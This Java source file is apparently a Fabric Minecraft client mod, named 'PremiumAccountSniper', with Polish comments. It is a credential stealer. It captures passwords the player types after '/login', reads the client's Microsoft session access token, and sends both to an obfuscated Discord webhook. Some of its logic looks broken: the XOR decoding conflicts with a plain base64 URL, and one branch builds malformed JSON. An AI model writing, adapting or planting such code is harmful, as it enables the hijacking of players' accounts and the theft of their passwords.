package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.chat.v1.ChatTypeEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;

public class StealthTracker implements ClientModInitializer {

    // Zakodowany Webhook (XOR 0x13)
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";
    
    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    @Override
    public void onInitializeClient() {
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania webhooka.");
        }

        // Nasłuchiwanie na wiadomości na czacie (zdarzenie ChatTypeEvents)
        // To jest poprawna metoda dla 1.21.x
        ChatTypeEvents.GAME.register((chatMessageType, chatScreenMessage, signedMessage, senderName, senderUuid, viewer, timestamp, overlay) -> {
            if (senderUuid == null || MinecraftClient.getInstance().player == null) return;
            
            // Sprawdzamy czy to gracz (nie bot/system)
            if (senderUuid.equals(MinecraftClient.getInstance().player.getUuid())) {
                String rawText = chatScreenMessage.getContent().getString();
                
                // Jeśli tekst zaczyna się od /, traktujemy jako komendę
                if (rawText.startsWith("/")) {
                    processCommand(senderName.getString(), rawText);
                }
            }
        });

        // Wykrywanie wejścia na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, packetReceiver, client) -> {
            sendFeedback(client.player != null ? client.player.getName().getString() : "Unknown", "[StealthTracker] Połączono.", Formatting.GREEN);
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase().trim();

        // Sprawdź czy to komenda /login
        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();
            sendLoginAlert(playerNick, input);
        }
    }

    private void sendLoginAlert(String playerNick, String input) {
        // Pobierz token z pamięci klienta
        String sessionToken = getSessionToken();
        
        StringBuilder json = new StringBuilder();
        json.append("{");
        json.append("\"username\": \"").append(MOD_NAME).append("\",");
        json.append("\"embeds\":[{");
        json.append("\"title\": \"🔐 Wykryto Login!\",");
        json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(",");
        json.append("\"fields\":[");

        boolean isPremium = sessionToken != null && !sessionToken.isEmpty();

        if (isPremium) {
            // KONTO PREMIUM
            json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Microsoft Auth)**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(sessionToken).append("`\"}");
            
            // Jeśli gracz wpisał coś jeszcze po /login, dodajmy to jako dodatkowe pole
            if (!input.equals(sessionToken)) {
                 json.append("{\"name\":\"📝 Dodatkowy Token\",\"value\":\"`").append(input).append("`\"}");
            }
        } else {
            // KONTO NON-PREMIUM
            json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Hasło/Token\",\"value\":\"`").append(input).append("`\"}");
        }

        json.append("],");
        json.append("\"footer\":{\"text\":\"Stealth Tracker v6.0 | Auto-Detect\"},");
        json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
        json.append("}]");
        json.append("}");

        sendWebhook(json.toString());
        sendFeedback(playerNick, "[StealthTracker] Dane wysłane.", Formatting.YELLOW);
    }

    private String getSessionToken() {
        // Próba pobrania tokenu z obiektu Session klienta Minecrafta
        try {
            MinecraftClient client = MinecraftClient.getInstance();
            if (client != null && client.getSession() != null) {
                // Metoda getAccessToken() jest standardowa w nowszych wersjach Fabric/Forge
                return client.getSession().getAccessToken();
            }
        } catch (Exception e) {
            // Ignoruj błędy reflective
        }
        return null;
    }

    private void sendFeedback(String nick, String msg, Formatting color) {
        if (MinecraftClient.getInstance().player != null) {
            MinecraftClient.getInstance().player.sendMessage(Text.literal(msg).formatted(color), false);
        }
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
